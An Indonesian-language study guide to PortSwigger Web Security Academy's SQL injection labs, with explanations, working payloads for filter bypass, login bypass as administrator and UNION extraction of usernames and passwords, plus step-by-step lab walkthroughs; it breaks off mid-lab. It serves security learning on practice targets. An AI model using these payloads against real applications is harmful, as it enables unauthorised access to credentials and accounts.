# SQL Injection — PortSwigger Web Security Academy

[🇬🇧 Read in English](sql-injection-en.md)

﷽

## Apa ini?

![sql-injection](images/overview/sql-injection.png)

Jalur pembelajaran ini memperkenalkan SQL injection (SQLi), kerentanan web yang kritis. Anda akan belajar cara mendeteksi dan mengeksploitasi SQLi untuk mengungkap data tersembunyi dan memanipulasi perilaku aplikasi, serta teknik esensial untuk mengamankan aplikasi dari serangan SQLi.

## Apa Itu SQL Injection (SQLi)?

SQL injection (SQLi) adalah kerentanan keamanan web yang memungkinkan penyerang untuk mengganggu kueri yang dibuat aplikasi ke basis datanya. Hal ini dapat memungkinkan penyerang untuk melihat data yang biasanya tidak bisa mereka ambil. Data ini mungkin termasuk data milik pengguna lain, atau data apa pun yang bisa diakses oleh aplikasi. Dalam banyak kasus, penyerang bisa memodifikasi atau menghapus data ini, menyebabkan perubahan persisten pada konten atau perilaku aplikasi.

Dalam beberapa situasi, penyerang bisa mengeksploitasi serangan SQL injection untuk mengkompromikan server underlying atau infrastruktur back-end lainnya. Hal ini juga memungkinkan mereka melakukan serangan denial-of-service.

## Dampak Serangan SQL Injection yang Berhasil

Serangan SQL injection yang berhasil dapat mengakibatkan akses tidak sah ke data sensitif, seperti:

- Kata sandi.
- Detail kartu kredit.
- Informasi pribadi pengguna.

> **Catatan:** Serangan SQL injection telah digunakan dalam banyak pelanggaran data berprofil tinggi selama bertahun-tahun. Hal ini menyebabkan kerusakan reputasi dan denda regulasi. Dalam beberapa kasus, penyerang bisa mendapatkan akses backdoor persisten ke sistem organisasi, yang mengarah pada kompromi jangka panjang yang bisa tidak terdeteksi dalam periode yang lama.

## Cara Mendeteksi Kerentanan SQL Injection

Anda bisa mendeteksi SQL injection secara manual menggunakan serangkaian pengujian sistematis terhadap setiap titik masuk (entry point) di aplikasi. Untuk melakukannya, Anda biasanya akan mengirimkan:

- Tanda kutip tunggal `'` dan mencari error atau anomali lainnya
- Beberapa sintaks spesifik SQL yang mengevaluasi ke nilai dasar (asli) dari titik masuk, dan ke nilai yang berbeda, serta mencari perbedaan sistematis dalam respons aplikasi.
- Kondisi boolean seperti `OR 1=1` dan `OR 1=2`, dan mencari perbedaan dalam respons aplikasi.
- Payload yang dirancang untuk memicu jeda waktu (time delay) saat dieksekusi di dalam kueri SQL, dan mencari perbedaan waktu respons.
- Payload OAST yang dirancang untuk memicu interaksi jaringan out-of-band saat dieksekusi di dalam kueri SQL, dan memantau interaksi yang nehasil.

> **Catatan:** Alternatifnya, Anda bisa menemukan sebagian besar kerentanan SQL Injection dengan cepat dan andal menggunakan Burp Scanner (Burp Suite).

### SQL Injection di Berbagai Bagian Kueri

Kebanyakan kerentanan SQL injection terjadi di dalam klausa `WHERE` dari kueri `SELECT`. Kebanyakan penguji berpengalaman sudah familiar dengan tipe SQL injection ini.

Namun, kerentanan SQL injection bisa terjadi di lokasi mana pun dalam kueri, dan di berbagai tipe kueri. Beberapa lokasi umum lain di mana SQL injection muncul adalah:

- Di statement `UPDATE`, dalam nilai yang diupdate atau klausa `WHERE`.
- Di statement `INSERT`, dalam nilai yang disisipkan.
- Di statement `SELECT`, dalam nama tabel atau kolom.
- Di statement `SELECT`, dalam klausa `ORDER BY`.

## Mengambil Data Tersembunyi

Bayangkan aplikasi belanja yang menampilkan produk di kategori berbeda. Saat pengguna mengklik kategori *Gifts*, browser mereka meminta URL:

```url
https://insecure-website.com/products?category=Gifts
```

Hal ini menyebabkan aplikasi membuat kueri SQL untuk mengambil detail produk yang relevan dari basis data:

```SQL
SELECT * FROM products WHERE category = 'Gifts' AND released = 1
```

Kueri SQL ini meminta basis data untuk mengembalikan:

- semua detail `(*)`
- dari tabel `products`
- di mana kategori adalah `Gifts`
- dan `released` adalah `1`

> **Catatan:** Pembatasan `released = 1` digunakan untuk menyembunyikan produk yang belum dirilis. Kita bisa asumsikan untuk produk yang belum dirilis, `released = 0`.

### Mengambil Data Tersembunyi - Lanjutan

Aplikasi tidak mengimplementasikan pertahanan apa pun terhadap serangan SQL injection. Artinya penyerang bisa membuat serangan seperti berikut, misalnya:

```url
https://insecure-website.com/products?category=Gifts'--
```

Ini menghasilkan kueri SQL:

```SQL
SELECT * FROM products WHERE category = 'Gifts'--' AND released = 1
```

Perhatikan bahwa `--` adalah penanda komentar di SQL. Artinya sisa kueri diinterpretasikan sebagai komentar, sehingga efektif menghapusnya. Dalam contoh ini, artinya kueri tidak lagi menyertakan `AND released = 1`. Sebagai hasilnya, semua produk ditampilkan, termasuk yang belum dirilis.

Anda bisa menggunakan serangan serupa untuk menyebabkan aplikasi menampilkan semua produk di kategori mana pun, termasuk kategori yang tidak mereka ketahui:

```url
https://insecure-website.com/products?category=Gifts'+OR+1=1--
```

Ini menghasilkan kueri SQL:

```SQL
SELECT * FROM products WHERE category = 'Gifts'+OR+1=1--' AND released = 1
```

Kueri yang dimodifikasi mengembalikan semua item di mana `category` adalah `Gifts`, ATAU `1` sama dengan `1`. Karena `1=1` selalu benar, kueri mengembalikan semua item.

> **Peringatan:** Hati-hati saat menyuntikkan kondisi `OR 1=1` ke dalam kueri SQL. Meskipun terlihat tidak berbahaya di konteks yang Anda suntikkan, umum bagi aplikasi untuk menggunakan data dari satu permintaan di beberapa kueri berbeda. Jika kondisi Anda sampai ke statement `UPDATE` atau `DELETE`, misalnya, bisa mengakibatkan kehilangan data secara tidak sengaja.

#### Lab: Kerentanan SQL Injection di Klausa WHERE Memungkinkan Pengambilan Data Tersembunyi

Lab ini berisi kerentanan SQL injection di filter kategori produk. Saat pengguna memilih kategori, aplikasi menjalankan kueri SQL seperti berikut:

```SQL
SELECT * FROM products WHERE category = 'Gifts' AND released = 1
```

<details>
<summary>Detail Lab, Screenshot & Walkthrough 0.1</summary>

Untuk menyelesaikan lab, lakukan serangan SQL injection yang menyebabkan aplikasi menampilkan satu atau lebih produk yang belum dirilis.

**Screenshots:**

![Lab: SQL injection in WHERE clause — belum selesai](images/lab-0.1-retrieving-hidden-data/access-lab-0.1.png)

![Burp — sadap kategori request](images/lab-0.1-retrieving-hidden-data/intercept-01.png)

![Repeater — tanda kutip tunggal `Lifestyle'` menimbulkan 500 error](images/lab-0.1-retrieving-hidden-data/01-error-single-quote.png)

![Repeater — komentari sisa dengan `Lifestyle'--` menghasilkan 200 OK](images/lab-0.1-retrieving-hidden-data/02-comment-out-rest.png)

![Repeater — kondisi false `Lifestyle'+OR+1=0--` hanya mengembalikan produk Lifestyle](images/lab-0.1-retrieving-hidden-data/03-or-1-0-false-condition.png)

![Repeater — kondisi true `Lifestyle'+OR+1=1--` mengembalikan semua produk](images/lab-0.1-retrieving-hidden-data/04-or-1-1-all-products.png)

![Lab selesai — "Congratulations, you solved the lab!"](images/lab-0.1-retrieving-hidden-data/05-lab-solved.png)

##### Tutorial

1. Buka lab dan sadap request kategori (`GET /filter?category=Lifestyle`), lalu kirim ke **Repeater**.
2. `category=Lifestyle'` → `500 Internal Server Error` (tanda kutip tunggal mematahkan kueri SQL).
3. `category=Lifestyle'--` → `200 OK` (`--` mengomentari sisa kueri, termasuk `AND released = 1`).
4. `category=Lifestyle'+OR+1=0--` → `200 OK` tetapi hanya produk `Lifestyle` yang dikembalikan (`1=0` false, jadi `OR` tidak menambah apa pun).
5. `category=Lifestyle'+OR+1=1--` → `200 OK` dan mengembalikan **semua** produk, termasuk yang belum dirilis (`1=1` selalu true) — **lab selesai**.

##### Referensi

<details>
<summary>1. From SQL Injection to Retrieve Hidden Data! — Intigriti</summary>

Platform: YouTube
Topik: SQL Injection — Retrieving Hidden Data
Video: https://www.youtube.com/watch?v=alTceRdSxS0
Tujuan: Memahami bagaimana SQL injection bisa digunakan untuk mengambil data yang disembunyikan oleh kondisi kueri aplikasi.

</details>

<details>
<summary>2. SQL Injection Lab #1 — Rana Khalil</summary>

Topik: SQL Injection Vulnerability in WHERE Clause Allowing Retrieval of Hidden Data
Video: https://www.youtube.com/watch?v=X1X1UdaC_90&t=1s
Tujuan: Mempelajari alur kerja praktis untuk mengidentifikasi dan memahami SQL injection di klausa WHERE.

</details>

<details>
<summary>3. SQL Injection Vulnerability in WHERE Clause — BlackArch/Burp by z3nsh3ll</summary>

Topik: SQL Injection — Retrieving Hidden Data
Video: https://www.youtube.com/watch?v=jTHz9Rz7oAo
Tujuan: Meninjau demonstrasi praktis melibatkan pengujian SQL injection dengan Burp Suite.

</details>

<details>
<summary>4. SQL Injection — Michael Sommer</summary>

Platform: YouTube
Video: https://www.youtube.com/watch?v=U1tfxVGLPAs&t=1s
Tujuan: Referensi tambahan untuk belajar tentang SQL injection dan aplikasinya secara praktis.

</details>

</details>

## Mengubah Logika Aplikasi

Bayangkan aplikasi yang memungkinkan pengguna login dengan nama pengguna dan kata sandi. Jika pengguna mengirimkan nama pengguna `wiener` dan kata sandi `bluecheese`, aplikasi memeriksa kredensial dengan menjalankan kueri SQL berikut:

```SQL
SELECT * FROM users WHERE username = 'wiener' AND password = 'bluecheese'
```

Jika kueri mengembalikan detail pengguna, login berhasil. Jika tidak, ditolak.

Dalam kasus ini, penyerang bisa login sebagai pengguna manapun tanpa perlu kata sandi. Mereka bisa melakukannya menggunakan urutan komentar SQL `--` untuk menghapus pemeriksaan kata sandi dari klausa `WHERE` kueri. Misalnya, mengirimkan nama pengguna `administrator'--` dan kata sandi kosong menghasilkan kueri berikut:

```SQL
SELECT * FROM users WHERE username = 'administrator'--' AND password = ''
```

Kueri ini mengembalikan pengguna yang `username`-nya `administrator` dan berhasil login penyerang sebagai pengguna tersebut.

#### Lab: Kerentanan SQL Injection Memungkinkan Bypass Login

Untuk menyelesaikan lab, lakukan serangan SQL injection yang login ke aplikasi sebagai pengguna `administrator`.

<details>
<summary>Detail Lab, Screenshot & Walkthrough 0.2</summary>

Lab ini berisi kerentanan SQL Injection di fungsi login.

**Screenshots:**

![Lab: SQL injection login bypass — belum selesai](images/lab-0.2-login-bypass/access-lab-0.2.png)

![Login — halaman My account](images/lab-0.2-login-bypass/go-my-account-and-login-0.2.png)

![Burp — kirim login ke Repeater](images/lab-0.2-login-bypass/repeater-0.2.png)

![Repeater — administrator' menimbulkan 500](images/lab-0.2-login-bypass/error-0.2.png)

![Intercept — teruskan administrator'--](images/lab-0.2-login-bypass/forward-0.2.png)

![My Account — login sebagai administrator](images/lab-0.2-login-bypass/my-account-get-login-administrator-0.2.png)

##### Tutorial

1. Sadap request login dan kirim ke **Repeater**.
2. `username=administrator'` → error `500`.
3. Teruskan request dengan `username=administrator'--`.
4. Login sebagai `administrator` — **lab selesai**.

##### Referensi

<details>
<summary>5. SQL Injection: Bypassing Login Authentication | PortSwigger (OLD) — Michael Sommer</summary>

Platform: YouTube
Video: https://www.youtube.com/watch?v=4FGkpyYYfCs&t=1s
Tujuan: Dalam episode ini, kita membawa SQL injection melampaui ekstraksi data dan menggunakannya untuk melewati autentikasi sepenuhnya. Dengan menyadap permintaan login di Burp Suite dan memanipulasi field username, kita login sebagai akun administrator — tanpa pernah mengetahui, atau memerlukan, kata sandi yang benar.

</details>

<details>
<summary>6. SQL Injection - Lab #2 SQL injection vulnerability allowing login bypass — Rana Khalil</summary>

Platform: Youtube
Video: https://www.youtube.com/watch?v=ML3aGaloczI&t=1s
Tujuan: Dalam video ini, kita membahas lab #2 di trek SQL injection di Web Security Academy. Lab ini berisi kerentanan SQL injection di fungsi login. Untuk menyelesaikan lab, kita melakukan serangan SQL injection yang melewati autentikasi dan memungkinkan kita login ke aplikasi sebagai pengguna administrator.

</details>

<details>
<summary> 7. SQL Injection Vulnerability Allowing Login Bypass — z3nsh3ll</summary>

Platform: Youtube
Video: https://www.youtube.com/watch?v=mS0A9e_oy8A&t=1s
Tujuan: Dalam video ini kita menyelesaikan lab akademi Burp Suite berjudul 'SQL injection vulnerability allowing login bypass'

</details>

</details>

## Serangan SQL Injection UNION

Saat aplikasi rentan terhadap SQL injection, dan hasil kueri dikembalikan dalam respons aplikasi, Anda bisa menggunakan kata kunci `UNION` untuk mengambil data dari tabel lain dalam basis data. Ini umum disebut sebagai SQL injection UNION Attack.

Kata kunci `UNION` memungkinkan Anda mengeksekusi satu atau lebih kueri `SELECT` tambahan dan menempelkan hasilnya ke kueri asli. Contoh:

```SQL
SELECT a, b FROM table1 UNION SELECT c, d FROM table2
```

Kueri SQL ini mengembalikan satu set hasil dengan dua kolom, berisi nilai dari kolom `a` dan `b` di `table1` dan kolom `c` dan `d` di `table2`.

### Serangan SQL Injection UNION - Lanjutan

Agar kueri `UNION` berfungsi, dua persyaratan utama harus terpenuhi:

- Kueri individual harus mengembalikan jumlah kolom yang sama.
- Tipe data di setiap kolom harus kompatibel antara kueri individual.

Untuk melakukan serangan SQL injection UNION, pastikan serangan Anda memenuhi kedua persyaratan ini. Biasanya melibatkan penentuan:

- Berapa banyak kolom yang dikembalikan dari kueri asli.
- Kolom mana yang dikembalikan dari kueri asli memiliki tipe data yang cocok untuk menampung hasil dari kueri yang disuntikkan.

### Menentukan Jumlah Kolom yang Diperlukan

Saat Anda melakukan serangan SQL injection UNION, ada dua metode efektif untuk menentukan berapa kolom yang dikembalikan dari kueri asli.

Satu metode melibatkan injeksi serangkaian klausa `ORDER BY` dan menaikkan indeks kolom yang ditentukan hingga terjadi error. Misalnya, jika titik injeksi adalah string yang dikutip di dalam klausa `WHERE` dari kueri asli, Anda akan mengirimkan:

```SQL
' ORDER BY 1--
' ORDER BY 2--
' ORDER BY 3--
dst.
```

Serangkaian payload ini memodifikasi kueri asli untuk mengurutkan hasil berdasarkan kolom berbeda di set hasil. Kolom dalam klausa `ORDER BY` bisa ditentukan oleh indeksnya, jadi Anda tidak perlu tahu nama kolom apa pun di set hasil. Basis data mengembalikan error, seperti:

```SQL
The ORDER BY position number 3 is out of range of the number of items in the select list.
```

Aplikasi mungkin benar-benar mengembalikan error basis data di respons HTTP-nya, tapi mungkin juga mengeluarkan respons error generik. Dalam kasus lain, mungkin hanya mengembalikan tidak ada hasil sama sekali. Bagaimanapun, selama Anda bisa mendeteksi perbedaan di respons, Anda bisa menyimpulkan berapa kolom yang dikembalikan dari kueri.

#### Menentukan Jumlah Kolom yang Diperlukan - Lanjutan

Metode kedua melibatkan pengiriman serangkaian payload `UNION SELECT` yang menentukan jumlah nilai null yang berbeda:

```SQL
' UNION SELECT NULL--
' UNION SELECT NULL,NULL--
' UNION SELECT NULL,NULL,NULL--
dst.
```

Jika jumlah null tidak cocok dengan jumlah kolom, basis data mengembalikan error, seperti:

```SQL
All queries combined using a UNION, INTERSECT or EXCEPT operator must have an equal number of expressions in their target lists.
```

Kita menggunakan `NULL` sebagai nilai yang dikembalikan dari kueri `SELECT` yang disuntikkan karena tipe data di setiap kolom harus kompatibel antara kueri asli dan yang disuntikkan. `NULL` bisa dikonversi ke setiap tipe data umum, jadi ini memaksimalkan peluang payload berhasil saat jumlah kolom sudah benar.

Seperti teknik `ORDER BY`, aplikasi mungkin benar-benar mengembalikan error basis data di respons HTTP-nya, tapi mungkin mengembalikan error generik atau hanya mengembalikan tidak ada hasil. Saat jumlah null cocok dengan jumlah kolom, basis data mengembalikan baris tambahan di set hasil, berisi nilai null di setiap kolom. Efek pada respons HTTP bergantung pada kode aplikasi. Jika Anda beruntung, Anda akan melihat konten tambahan di dalam respons, seperti baris ekstra pada tabel HTML. Jika tidak, nilai null mungkin memicu error berbeda, seperti `NullPointerException`. Dalam kasus terburuk, respons mungkin terlihat sama seperti respons yang disebabkan oleh jumlah null yang salah. Ini akan membuat metode ini tidak efektif.

##### Lab: Serangan SQL Injection UNION, Menentukan Jumlah Kolom yang Dikembalikan oleh Kueri

Lab ini berisi kerentanan SQL injection di filter kategori produk. Hasil dari kueri dikembalikan di respons aplikasi, jadi Anda bisa menggunakan serangan UNION untuk mengambil data dari tabel lain. Langkah pertama dari serangan seperti itu adalah menentukan jumlah kolom yang dikembalikan oleh kueri. Anda kemudian akan menggunakan teknik ini di lab selanjutnya untuk membangun serangan penuh.

<details>
<summary>Detail Lab, Screenshot & Walkthrough 0.3</summary>

Untuk menyelesaikan lab, tentukan jumlah kolom yang dikembalikan oleh kueri dengan melakukan serangan SQL injection UNION yang mengembalikan baris tambahan berisi nilai null.

**Screenshots:**

![Lab: UNION menentukan jumlah kolom — belum selesai](images/lab-0.3-union-column-count/access-lab-0.3.png)

![Toko — Pets kategori search](images/lab-0.3-union-column-count/go-to-search-parameter-Pets-0.3.png)

![Burp — sadap Pets request](images/lab-0.3-union-column-count/intercept-0.3.png)

![Repeater — single quote error](images/lab-0.3-union-column-count/error-0.3.png)

![Repeater — komentar dengan --](images/lab-0.3-union-column-count/comments-0.3.png)

![Repeater — ORDER BY 1 (200)](images/lab-0.3-union-column-count/ORDER-BY-1-0.3.png)

![Repeater — ORDER BY 2 (200)](images/lab-0.3-union-column-count/ORDER-BY-2-0.3.png)

![Repeater — ORDER BY 3 (200)](images/lab-0.3-union-column-count/ORDER-BY-3-0.3.png)

![Repeater — ORDER BY 4 (error)](images/lab-0.3-union-column-count/Error-in-ORDER-BY-4-0.3.png)

![Repeater — tiga kolom dikonfirmasi](images/lab-0.3-union-column-count/ORDER-BY-give-a-detected-select-table-in-3-0.3.png)

![Repeater — UNION SELECT dengan +NULL](images/lab-0.3-union-column-count/add-+-repersentation-0.3.png)

![Repeater — UNION SELECT NULL,NULL,NULL](images/lab-0.3-union-column-count/change-NULL-0.3.png)

![Repeater — UNION diterima (200)](images/lab-0.3-union-column-count/success-0.3.png)

##### Tutorial

1. Kirim request `category=Pets` ke **Repeater**.
2. `category='` → error; `category='--` → `200`.
3. Jumlah kolom dengan `ORDER BY`:
   ```sql
   category=' ORDER BY 1--    → 200
   category=' ORDER BY 4--    → 500 (tiga kolom)
   ```
4. `category=' UNION SELECT 1,2,3--` → `500`.
5. `category=' UNION SELECT NULL,+NULL,+NULL--` → `200` — **lab selesai**.

##### Referensi

<details>
<summary>8. SQL Injection - Lab #3 SQLI UNION attack determining the number of columns returned by query — Rana Khalil</summary>

Platform: YouTube
Video: https://www.youtube.com/watch?v=umXGHbEyW5I
Tujuan: Lab ini berisi kerentanan SQL injection di field filter kategori produk. Kerentanan ini bisa dieksploitasi menggunakan serangan UNION untuk mengambil data dari tabel lain. Untuk menyelesaikan lab, kita melakukan serangan SQL injection yang menentukan jumlah kolom yang dikembalikan oleh kueri. Ini adalah langkah pertama dari serangan SQL injection UNION. Kita akan menggunakan teknik ini di lab selanjutnya untuk membangun serangan penuh.

</details>

<details>
<summary> 9. SQL UNION Attack - Determining the Number of Columns Returned by Query — z3nsh3ll</summary>

Platform: Youtube
Video: https://www.youtube.com/watch?v=mS0A9e_oy8A&t=1s
Tujuan: Lab ini disediakan oleh burp suite web security academy untuk belajar serangan SQL injection union injection. Tugasnya adalah 'menentukan jumlah kolom yang dikembalikan oleh kueri'. 
</details>

</details>

#### Sintaks Khusus Basis Data

Di Oracle, setiap kueri `SELECT` harus menggunakan kata kunci `FROM` dan menentukan tabel yang valid. Ada tabel bawaan di Oracle bernama `dual` yang bisa digunakan untuk tujuan ini. Jadi kueri yang disuntikkan di Oracle harus terlihat seperti:

```SQL
' UNION SELECT NULL FROM DUAL--
```

Payload yang dijelaskan menggunakan urutan komentar double-dash `--` untuk mengomentari sisa kueri asli setelah titik injeksi. Di MySQL, urutan double-dash harus diikuti spasi. Alternatifnya, karakter hash `#` bisa digunakan untuk mengidentifikasi komentar.

> **Catatan:** Untuk detail lebih lanjut tentang sintaks khusus basis data, lihat [SQL Injection cheatsheet](https://portswigger.net/web-security/sql-injection/cheat-sheet).

### Menemukan Kolom dengan Tipe Data Berguna

Serangan SQL injection UNION memungkinkan Anda mengambil hasil dari kueri yang disuntikkan. Data menarik yang ingin Anda ambil biasanya berupa string. Artinya Anda perlu menemukan satu atau lebih kolom di hasil kueri asli yang tipe datanya adalah, atau kompatibel dengan, data string.

Setelah Anda menentukan jumlah kolom yang diperlukan, Anda bisa memeriksa setiap kolom untuk menguji apakah ia bisa menampung data string. Anda bisa mengirimkan serangkaian payload `UNION SELECT` yang menempatkan nilai string ke setiap kolom secara bergantian. Misalnya, jika kueri mengembalikan empat kolom, Anda akan mengirimkan:

```SQL
' UNION SELECT 'a',NULL,NULL,NULL--
' UNION SELECT NULL,'a',NULL,NULL--
' UNION SELECT NULL,NULL,'a',NULL--
' UNION SELECT NULL,NULL,NULL,'a'--
```

Jika tipe data kolom tidak kompatibel dengan data string, kueri yang disuntikkan akan menyebabkan error basis data, seperti:

```SQL
Conversion failed when converting the varchar value 'a' to data type int.
```

Jika error tidak terjadi, dan respons aplikasi berisi konten tambahan termasuk nilai string yang disuntikkan, maka kolom yang relevan cocok untuk mengambil data string.

##### Lab: Serangan SQL Injection UNION, Menemukan Kolom yang Berisi Teks

Lab ini berisi kerentanan SQL injection di filter kategori produk. Hasil dari kueri dikembalikan di respons aplikasi, jadi Anda bisa menggunakan serangan UNION untuk mengambil data dari tabel lain. Untuk membangun serangan seperti itu, Anda pertama perlu menentukan jumlah kolom yang dikembalikan oleh kueri. Anda bisa melakukannya menggunakan teknik yang Anda pelajari di lab sebelumnya. Langkah selanjutnya adalah mengidentifikasi kolom yang kompatibel dengan data string.

<details>
<summary>Detail Lab, Screenshot & Walkthrough 0.4</summary>

Lab akan memberikan nilai acak yang perlu Anda buat muncul di hasil kueri. Untuk menyelesaikan lab, lakukan serangan SQL injection UNION yang mengembalikan baris tambahan berisi nilai yang disediakan. Teknik ini membantu Anda menentukan kolom mana yang kompatibel dengan data string.

**Screenshots:**

![Lab: UNION mencari kolom teks — belum selesai](images/lab-0.4-union-text-column/access-lab-0.4.png)

![Toko — Gifts kategori](images/lab-0.4-union-text-column/Open-Gifts-parameter-0.4.png)

![Burp — sadap and Repeater](images/lab-0.4-union-text-column/intercept-and-repeater-0.4.png)

![Repeater — single quote error](images/lab-0.4-union-text-column/error-0.4.png)

![Repeater — komentar dengan --](images/lab-0.4-union-text-column/comments-0.4.png)

![Repeater — ORDER BY 1](images/lab-0.4-union-text-column/ORDER-BY-1-0.4.png)

![Repeater — ORDER BY 2](images/lab-0.4-union-text-column/ORDER-BY-2-0.4.png)

![Repeater — ORDER BY 3](images/lab-0.4-union-text-column/ORDER-BY-3-0.4.png)

![Repeater — ORDER BY 4 error](images/lab-0.4-union-text-column/Error-in-ORDER-BY-4-0.4.png)

![Repeater — UNION SELECT NULL,NULL,NULL](images/lab-0.4-union-text-column/change-NULL-0.4.png)

![Lab solved — 'AAAA' tampil](images/lab-0.4-union-text-column/response-success-0.4.png)

##### Tutorial

1. Kirim request `category=Gifts` ke **Repeater**.
2. `category=Gifts'--` → `200`.
3. `category=Gifts' ORDER BY 4--` → error (tiga kolom).
4. `category=Gifts' UNION SELECT NULL,NULL,NULL--` → `200`.
5. `category=Gifts' UNION SELECT NULL,'AAAA',NULL--` → `'AAAA'` tampil — **lab selesai**.

##### Referensi

<details>
<summary>10. SQL Injection - Lab #4 SQL injection UNION attack, finding a column containing text — Rana Khalil</summary>

Platform: YouTube
Video: https://www.youtube.com/watch?v=SGBTC5D7DTs
Tujuan: Lab ini berisi kerentanan SQL injection di filter kategori produk. Untuk menyelesaikan lab, kita melakukan serangan SQL injection yang mengembalikan baris tambahan berisi nilai yang disediakan. Teknik ini membantu kita menentukan kolom mana yang kompatibel dengan data string.

</details>

<details>
<summary> 11. SQL Union Attack - Finding a Column Containing Text — z3nsh3ll</summary>

Platform: Youtube
Video: https://www.youtube.com/watch?v=itECw0Yn8tQ
Tujuan: Lab ini disediakan oleh Burp Web Security Academy. Kita menyelesaikan tantangan 'menemukan kolom yang berisi teks'
</details>

</details>

### Menggunakan Serangan SQL Injection UNION untuk Mengambil Data Menarik

Saat Anda sudah menentukan jumlah kolom yang dikembalikan kueri asli dan menemukan kolom mana yang bisa menampung data string, Anda siap mengambil data menarik.

Asumsikan bahwa:

- Kueri asli mengembalikan dua kolom, keduanya bisa menampung data string.
- Titik injeksi adalah string yang dikutip di dalam klausa `WHERE`.
- Basis data berisi tabel bernama `users` dengan kolom `username` dan `password`

Dalam contoh ini, Anda bisa mengambil isi tabel `users` dengan mengirimkan input:

```sql
' UNION SELECT username, password FROM users--
```

Untuk melakukan serangan ini, Anda perlu tahu ada tabel bernama `users` dengan dua kolom bernama `username` dan `password`. Tanpa info ini, Anda harus menebak nama tabel dan kolom. Semua basis data modern menyediakan cara untuk memeriksa struktur basis data, dan menentukan tabel dan kolom apa yang mereka miliki.

##### Lab: Serangan SQL Injection UNION, Mengambil Data dari Tabel Lain

Lab ini berisi kerentanan SQL Injection di filter kategori produk. Hasil dari kueri dikembalikan di respons aplikasi, jadi Anda bisa menggunakan serangan UNION untuk mengambil data dari tabel lain. Untuk membangun serangan seperti itu, Anda perlu menggabungkan beberapa teknik yang Anda pelajari di lab sebelumnya.

<details>
<summary>Detail Lab, Screenshot & Walkthrough 0.5</summary>

Basis data berisi tabel berbeda bernama `users`, dengan kolom bernama `username` dan `password`.

Untuk menyelesaikan lab, lakukan serangan SQL injection UNION yang mengambil semua nama pengguna dan kata sandi, dan gunakan informasi untuk login sebagai pengguna `administrator`.

**Screenshots:**

![Lab: UNION mengambil data dari tabel lain — belum selesai](images/lab-0.5-union-retrieve-data/access-lab-0.5.png)

![Toko — Gifts kategori](images/lab-0.5-union-retrieve-data/Open-Gifts-parameter-0.5.png)

![Burp — sadap and Repeater](images/lab-0.5-union-retrieve-data/intercept-and-repeater-0.5.png)

![Repeater — single quote error](images/lab-0.5-union-retrieve-data/error-0.5.png)

![Repeater — komentar dengan --](images/lab-0.5-union-retrieve-data/comments-0.5.png)

![Repeater — ORDER BY 1](images/lab-0.5-union-retrieve-data/ORDER-BY-1-0.5.png)

![Repeater — ORDER BY 2](images/lab-0.5-union-retrieve-data/ORDER-BY-2-0.5.png)

![Repeater — ORDER BY 3 error](images/lab-0.5-union-retrieve-data/error-in-ORDER-BY-3-0.5.png)

![Repeater — UNION SELECT NULL,NULL](images/lab-0.5-union-retrieve-data/change-NULL-0.5.png)

![Repeater — UNION SELECT 'a','b'](images/lab-0.5-union-retrieve-data/change-tables-input-string-0.5.png)

![Repeater — UNION SELECT username,password](images/lab-0.5-union-retrieve-data/statments-username-password-0.5.png)

![Burp — open response](images/lab-0.5-union-retrieve-data/open-respone-0.5.png)

![Burp — copy response URL](images/lab-0.5-union-retrieve-data/copy-paste-url-0.5.png)

![Toko — username,password bocor](images/lab-0.5-union-retrieve-data/leak-0.5.png)

![Login — administrator](images/lab-0.5-union-retrieve-data/login-0.5.png)

![Lab solved — login sebagai administrator](images/lab-0.5-union-retrieve-data/success-login-0.5.png)

##### Tutorial

1. Kirim request `category=Gifts` ke **Repeater**.
2. `category=Gifts'--` → `200`; `category=Gifts' ORDER BY 3--` → error (dua kolom).
3. `category=Gifts' UNION SELECT NULL,NULL--` dan `...UNION SELECT 'A','B'--` → `200`.
4. `category=Gifts' UNION SELECT username,password from users--` → kredensial bocor.
5. Login sebagai `administrator` — **lab selesai**.

##### Referensi

<details>
<summary> 12. UNION SQL Injection to Extract Data From Other Tables! — Intigriti</summary>

Platform: Youtube
Video: https://www.youtube.com/watch?v=PLa_oQtMl1U
Tujuan: Dalam video ini, kita akan melihat kueri UNION SELECT untuk mengekstrak data dari tabel basis data lain. 
</details>

<details>
<summary>13. SQL Injection - Lab #5 SQL injection UNION attack, retrieving data from other tables — Rana Khalil</summary>

Platform: YouTube
Video: https://www.youtube.com/watch?v=6Dsj5SqR944
Tujuan: Lab ini berisi kerentanan SQL injection di field kategori produk. Untuk menyelesaikan lab, kita melakukan serangan UNION based SQL injection yang mengambil username dan password pengguna aplikasi.

</details>

<details>
<summary> 14. SQL Union Attack Retrieving Data From Other Tables — z3nsh3ll</summary>

Platform: Youtube
Video: https://www.youtube.com/watch?v=ushDHoJbwEc
Tujuan: Dalam video ini kita menyelesaikan lab Burp Suite Web Academy - "SQL Union Attack Retrieving Data From Other Tables"
</details>

</details>

### Mengambil Beberapa Nilai dalam Satu Kolom

Dalam beberapa kasus, kueri di contoh sebelumnya mungkin hanya mengembalikan satu kolom.

Anda bisa mengambil beberapa nilai bersama dalam kolom tunggal ini dengan menggabungkan (concatenate) nilainya. Anda bisa menyertakan pemisah untuk membedakan nilai yang digabungkan. Misalnya, di Oracle Anda bisa mengirimkan input:

```sql
` UNION SELECT username || '~' || password FROM users--
```

Ini menggunakan urutan double-pipe `||` yang merupakan operator concatenation string di Oracle. Kueri yang disuntikkan menggabungkan nilai field `username` dan `password`, dipisahkan oleh karakter `~`.

Hasil dari kueri berisi semua username dan password, misalnya:

```
administrator~s3cure
wiener~peter
carlos~montoya
```

> **Catatan:** Basis data berbeda menggunakan sintaks berbeda untuk concatenation string. Untuk detail lebih lanjut, lihat [SQL injection cheatsheet](https://portswigger.net/web-security/sql-injection/cheat-sheet)

##### Lab: Serangan SQL Injection UNION, Mengambil Beberapa Nilai dalam Satu Kolom

Lab ini berisi kerentanan SQL injection di filter kategori produk. Hasil dari kueri dikembalikan di respons aplikasi jadi Anda bisa menggunakan serangan UNION untuk mengambil data dari tabel lain.

<details>
<summary>Detail Lab, Screenshot & Walkthrough 0.6</summary>

Basis data berisi tabel berbeda bernama `users`, dengan kolom bernama `username` dan `password`.

Untuk menyelesaikan lab, lakukan serangan SQL injection UNION yang mengambil semua username dan password, dan gunakan informasi untuk login sebagai pengguna `administrator`.

> **Catatan:** Anda bisa menemukan beberapa payload berguna di [SQL injection cheat sheet](https://portswigger.net/web-security/sql-injection/cheat-sheet).

**Screenshots:**

![Lab: UNION mengambil banyak nilai dalam satu kolom — belum selesai](images/lab-0.6-union-multiple-values/access-lab-0.6.png)

![Toko — Pets kategori](images/lab-0.6-union-multiple-values/Open-Pets-parameter-0.6.png)

